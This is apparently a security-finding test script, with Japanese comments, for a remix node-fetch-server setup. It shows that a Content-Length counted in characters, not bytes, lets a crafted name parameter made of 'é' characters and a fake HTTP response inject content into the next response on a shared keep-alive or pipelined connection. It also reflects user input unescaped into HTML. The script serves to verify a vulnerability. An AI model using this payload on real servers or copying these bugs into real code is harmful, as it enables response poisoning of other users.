// F-34 / 実装から: Fetch の応答の Content-Length が本文と合わないとき、HTTP/1.1 の keep-alive 接続で次の応答の境界がずれるか
// 対照は Content-Length だけを変える(正しい値 / 文字数で数えた値)。クライアントは node の http.Agent(keepAlive, maxSockets 1)
import http from 'node:http'
import { createRequestListener } from 'remix/node-fetch-server'
let body = (q) => new URL(q.url).searchParams.get('name') ?? ''
const page = (name) => `<p>${name}</p>`
const variants = {
  correct: (s) => String(Buffer.byteLength(s)),
  stringLength: (s) => String(s.length), // よくある書き間違い: 文字数で数える
}
for (let [label, cl] of Object.entries(variants)) {
  let s = http.createServer(createRequestListener((request) => { let t = page(body(request)); return new Response(t, { headers: { 'Content-Type': 'text/html', 'Content-Length': cl(t) } }) }))
  await new Promise(r => s.listen(0, '127.0.0.1', r))
  let agent = new http.Agent({ keepAlive: true, maxSockets: 1 })
  const get = (path) => new Promise((resolve) => { let rq = http.get({ host: '127.0.0.1', port: s.address().port, path, agent }, (res) => { let d = ''; res.on('data', c => d += c); res.on('end', () => resolve(`${res.statusCode} ${JSON.stringify(d)}`)) }); rq.on('error', e => resolve('ERR ' + e.code + ' ' + e.message.slice(0, 60))) })
  // 1 本目: 攻撃者の名前(多バイト文字 + 応答に見える文字列)
  let inj = 'HTTP/1.1 200 OK\r\nContent-Length: 13\r\n\r\nINJECTED!'
  let evilName = 'é'.repeat(Buffer.byteLength(inj + '</p>')) + inj // 余るバイト数 = é の数 = 末尾の偽の応答の長さ
  let [a, b] = await Promise.all([get('/?name=' + encodeURIComponent(evilName)), get('/?name=victim')])
  console.log(`[${label}] 1st:`, a.slice(0, 80))
  console.log(`[${label}] 2nd (victim):`, b)
  agent.destroy(); s.close()
}
// 2: 1 本の接続に 2 つの要求をパイプラインで送り、Content-Length どおりに応答を切り分ける(プロキシが接続を使い回す形)
import net from 'node:net'
function splitResponses(buf) {
  let out = []
  while (buf.length) {
    let i = buf.indexOf('\r\n\r\n'); if (i < 0) break
    let head = buf.slice(0, i).toString('latin1'); let m = /content-length: *(\d+)/i.exec(head); let n = m ? Number(m[1]) : 0
    out.push(head.split('\r\n')[0] + ' body=' + JSON.stringify(buf.slice(i + 4, i + 4 + n).toString())); buf = buf.slice(i + 4 + n)
  }
  return out
}
for (let [label, cl] of Object.entries(variants)) {
  let s = http.createServer(createRequestListener((request) => { let t = page(body(request)); return new Response(t, { headers: { 'Content-Type': 'text/html', 'Content-Length': cl(t) } }) }))
  await new Promise(r => s.listen(0, '127.0.0.1', r))
  let inj = 'HTTP/1.1 200 OK\r\nContent-Length: 13\r\n\r\nINJECTED!'
  let evilName = 'é'.repeat(Buffer.byteLength(inj + '</p>')) + inj
  let buf = await new Promise((resolve) => { let c = net.connect(s.address().port, '127.0.0.1'); let chunks = []; c.on('data', d => chunks.push(d)); c.on('close', () => resolve(Buffer.concat(chunks)));
    c.write(`GET /?name=${encodeURIComponent(evilName)} HTTP/1.1\r\nHost: h\r\n\r\nGET /?name=victim HTTP/1.1\r\nHost: h\r\nConnection: close\r\n\r\n`) })
  console.log(`[pipelined ${label}]`, splitResponses(buf).map(x => x.slice(0, 70)).join('  ||  '))
  s.close()
}
process.exit(0)
